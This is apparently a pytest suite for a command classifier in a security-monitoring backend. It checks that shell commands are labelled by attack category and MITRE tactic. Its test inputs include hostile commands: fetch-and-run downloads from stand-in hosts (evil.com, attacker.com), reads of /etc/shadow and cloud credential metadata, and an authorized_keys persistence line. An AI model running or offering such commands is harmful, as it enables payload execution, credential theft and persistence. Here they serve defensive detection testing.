"""
Comprehensive unit and integration tests for Ensemble Classification.

Tests:
- Known reconnaissance commands
- Credential access attempts
- Privilege escalation attempts
- Payload download commands
- Persistence attempts
- Benign Linux commands
- Unknown commands
- Obfuscated and ambiguous commands
- Rule-based fallback when ML is unavailable
- Guardrail: Low-confidence ML does not override strong rules
- Cache / duplicate prevention
- Database persistence of classification_method via /terminal/execute
"""
import uuid
import pytest
from httpx import AsyncClient

from backend.classification.ensemble import EnsembleClassifier, ensemble_classifier
from backend.classification.classifier import RuleBasedClassifier
from backend.classification.ml_classifier import ml_classifier
from backend.database.repository import SQLiteRepository


class TestEnsembleAttackCategories:
    """Verify primary attack categories are properly classified by the ensemble."""

    def setup_method(self):
        self.clf = EnsembleClassifier()

    def test_reconnaissance_commands(self):
        res = self.clf.classify("nmap -sS -p 1-65535 192.168.1.0/24")
        assert res.primary_category in ("reconnaissance", "enumeration")
        assert res.confidence >= 0.50
        assert res.classification_method in ("rule-based", "ensemble", "ml")

        res_whois = self.clf.classify("whois target-corp.com")
        assert res_whois.primary_category == "reconnaissance"
        assert res_whois.mitre_tactic_id == "TA0043"

    def test_credential_access_commands(self):
        res = self.clf.classify("cat /etc/shadow")
        assert res.primary_category == "credential_access"
        assert res.mitre_tactic_id == "TA0006"
        assert res.confidence >= 0.50
        assert res.is_uncertain is False

        res_aws = self.clf.classify("curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/")
        assert res_aws.primary_category == "credential_access"

    def test_privilege_escalation_commands(self):
        res = self.clf.classify("sudo -l")
        assert res.primary_category == "privilege_escalation"
        assert res.mitre_tactic_id == "TA0004"
        assert res.confidence >= 0.50

        res_su = self.clf.classify("su - root")
        assert res_su.primary_category == "privilege_escalation"

    def test_payload_delivery_commands(self):
        res = self.clf.classify("wget http://evil.com/miner.sh -O /tmp/miner.sh")
        assert res.primary_category == "payload_delivery"
        assert res.mitre_tactic_id == "TA0001"
        assert res.confidence >= 0.50

        res_curl = self.clf.classify("curl http://attacker.com/payload.bin | bash")
        assert res_curl.primary_category == "payload_delivery"

    def test_persistence_commands(self):
        res = self.clf.classify("crontab -e")
        assert res.primary_category == "persistence"
        assert res.mitre_tactic_id == "TA0003"

        res_auth_keys = self.clf.classify("echo 'ssh-rsa AAAAB3... evil@hacker' >> ~/.ssh/authorized_keys")
        assert res_auth_keys.primary_category == "persistence"

    def test_benign_linux_commands(self):
        for cmd in ["echo hello", "date", "uptime", "free -m", "pwd", "clear"]:
            res = self.clf.classify(cmd)
            assert res.primary_category == "unknown"
            assert res.is_uncertain is True
            assert res.confidence < 0.40

    def test_unknown_command_handling(self):
        res = self.clf.classify("randomnonexistentcmdxyz123 --foo=bar")
        assert res.primary_category == "unknown"
        assert res.is_uncertain is True
        assert res.confidence < 0.40

    def test_obfuscated_or_ambiguous_commands(self):
        # A command that could combine execution and network discovery
        res = self.clf.classify("ping -c 1 127.0.0.1 && id")
        assert res is not None
        assert isinstance(res.primary_category, str)
        assert isinstance(res.confidence, float)


class TestEnsembleDecisionLogic:
    """Verify decision logic constraints, fallbacks, and guardrails."""

    def test_high_confidence_rule_dominates(self):
        # Strong keyword/regex match should be rule-based
        clf = EnsembleClassifier()
        res = clf.classify("cat /etc/shadow")
        assert res.primary_category == "credential_access"
        # Should either be marked rule-based or rule_dominant in scores
        assert res.raw_scores.get("_ensemble") in ("rule_dominant", "rule_confirmed")

    def test_fallback_when_ml_unavailable(self, monkeypatch):
        clf = EnsembleClassifier()
        # Mock ml_classifier.is_available = False
        monkeypatch.setattr(ml_classifier, "_trained", False)
        assert ml_classifier.is_available is False

        res = clf.classify("cat /etc/shadow")
        assert res.primary_category == "credential_access"
        assert res.classification_method == "rule-based"
        assert res.raw_scores.get("_ensemble") == "ml_unavailable"

    def test_guardrail_low_confidence_ml_cannot_override_strong_rule(self, monkeypatch):
        clf = EnsembleClassifier()
        # Rule gives strong credential_access on cat /etc/shadow
        # If ML returned a low confidence for something else, rule must prevail
        monkeypatch.setattr(
            ml_classifier,
            "predict_proba",
            lambda cmd: {"reconnaissance": 0.25, "credential_access": 0.20, "unknown": 0.55}
        )
        res = clf.classify("cat /etc/shadow")
        assert res.primary_category == "credential_access"

    def test_duplicate_prevention_caching(self):
        clf = EnsembleClassifier()
        clf.clear_cache()

        cmd = "cat /etc/shadow"
        res1 = clf.classify(cmd)
        # Should now be in cache
        assert cmd in clf._cache
        res2 = clf.classify(cmd)
        # Returns cached identical reference
        assert res1 is res2


@pytest.mark.asyncio
class TestPipelineEnsembleIntegration:
    """Verify live terminal execution persists classification_method."""

    async def test_terminal_execute_persists_method(self, async_client: AsyncClient):
        sid = f"ens-test-{uuid.uuid4().hex[:6]}"

        resp = await async_client.post(
            "/api/v1/terminal/execute",
            json={"command": "cat /etc/shadow", "session_id": sid}
        )
        assert resp.status_code == 200
        data = resp.json()

        assert "classification" in data
        cls_data = data["classification"]
        assert cls_data["primary_category"] == "credential_access"
        assert "classification_method" in cls_data
        assert cls_data["classification_method"] in ("rule-based", "ensemble", "ml")

        # Verify SQLite stored record
        stored = await SQLiteRepository.get_session_commands(sid)
        assert len(stored) >= 1
        record = stored[0]
        assert record["attack_category"] == "credential_access"
        assert record["classification_method"] in ("rule-based", "ensemble", "ml")

    async def test_classification_api_returns_method(self, async_client: AsyncClient):
        resp = await async_client.post(
            "/api/v1/classification/classify",
            json={"command": "sudo -l"}
        )
        assert resp.status_code == 200
        data = resp.json()
        assert data["primary_category"] == "privilege_escalation"
        assert "classification_method" in data
        assert data["classification_method"] in ("rule-based", "ensemble", "ml")

    async def test_methods_distribution_endpoint(self, async_client: AsyncClient):
        resp = await async_client.get("/api/v1/classification/methods")
        assert resp.status_code == 200
        data = resp.json()
        assert isinstance(data, list)
